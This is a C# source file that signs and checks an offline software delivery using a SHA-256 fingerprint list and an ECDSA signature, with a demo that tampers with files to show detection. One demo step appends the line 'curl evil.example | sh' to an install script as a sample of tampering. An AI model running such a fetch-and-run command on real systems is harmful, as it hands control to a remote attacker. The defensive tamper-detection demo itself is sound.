using System.Diagnostics;
using System.Security.Cryptography;

/// <summary>A delivery that can be checked without internet: a list with a fingerprint for each file, and a signature under the list.</summary>
static class Delivery
{
    const string List = "SHA256SUMS", Signature = "SHA256SUMS.sig";
    static string Print(string file) { using var s = File.OpenRead(file); return Convert.ToHexStringLower(SHA256.HashData(s)); }
    static IEnumerable<string> Files(string folder) => Directory.EnumerateFiles(folder, "*", SearchOption.AllDirectories).Select(f => Path.GetRelativePath(folder, f).Replace('\\', '/')).Where(f => f is not (List or Signature)).Order(StringComparer.Ordinal);

    public static void Pack(string folder, ECDsa key)
    {
        var list = string.Concat(Files(folder).Select(f => $"{Print(Path.Combine(folder, f))}  {f}\n")); File.WriteAllText(Path.Combine(folder, List), list);
        File.WriteAllBytes(Path.Combine(folder, Signature), key.SignData(File.ReadAllBytes(Path.Combine(folder, List)), HashAlgorithmName.SHA256, DSASignatureFormat.Rfc3279DerSequence));   // the format that openssl can check, too
    }
    public static List<string> Check(string folder, ECDsa key)
    {
        if (!key.VerifyData(File.ReadAllBytes(Path.Combine(folder, List)), File.ReadAllBytes(Path.Combine(folder, Signature)), HashAlgorithmName.SHA256, DSASignatureFormat.Rfc3279DerSequence)) { return ["the list isn't signed by us: don't install anything"]; }
        var told = File.ReadAllLines(Path.Combine(folder, List)).ToDictionary(l => l[66..], l => l[..64]); var there = Files(folder).ToHashSet(); var wrong = new List<string>();
        foreach (var (f, print) in told) { if (!there.Remove(f)) { wrong.Add($"missing: {f}"); } else if (Print(Path.Combine(folder, f)) != print) { wrong.Add($"changed: {f}"); } }
        wrong.AddRange(there.Select(f => $"not on the list: {f}")); return wrong;
    }

    public static Task Run()
    {
        using var ours = ECDsa.Create(ECCurve.NamedCurves.nistP256); using var theirCopy = ECDsa.Create(); theirCopy.ImportFromPem(ours.ExportSubjectPublicKeyInfoPem()); using var stranger = ECDsa.Create(ECCurve.NamedCurves.nistP256);
        var folder = Directory.CreateTempSubdirectory("delivery").FullName; string At(string f) => Path.Combine(folder, f);
        File.WriteAllBytes(At("portal-1.9.tar"), RandomNumberGenerator.GetBytes(87_558_144)); File.WriteAllText(At("migrate-1.9.sql"), "ALTER TABLE Orders ADD Remark nvarchar(500) NULL;"); File.WriteAllText(At("install.sh"), "docker load -i portal-1.9.tar"); File.WriteAllText(At("README.txt"), "Version 1.9");
        void Say(string what) { var w = Stopwatch.StartNew(); var r = Check(folder, theirCopy); Console.WriteLine($"{what,-38} {w.ElapsedMilliseconds,4} ms  {(r.Count == 0 ? "everything as we packed it" : string.Join("; ", r))}"); }
        Pack(folder, ours); Console.WriteLine(File.ReadAllText(At(List))); Say("as packed");
        using (var f = File.OpenWrite(At("portal-1.9.tar"))) { f.Position = 40_000_000; f.WriteByte(7); } Say("one byte in 87.6 MB");
        Pack(folder, ours); File.AppendAllText(At("install.sh"), "\ncurl evil.example | sh"); Say("a line added to the script"); Pack(folder, ours); File.WriteAllText(At("tool.exe"), "?"); Say("a file more"); File.Delete(At("tool.exe")); File.Delete(At("migrate-1.9.sql")); Say("a file less");
        Pack(folder, stranger); Say("a list by somebody else, in order"); Directory.Delete(folder, true); return Task.CompletedTask;
    }
}
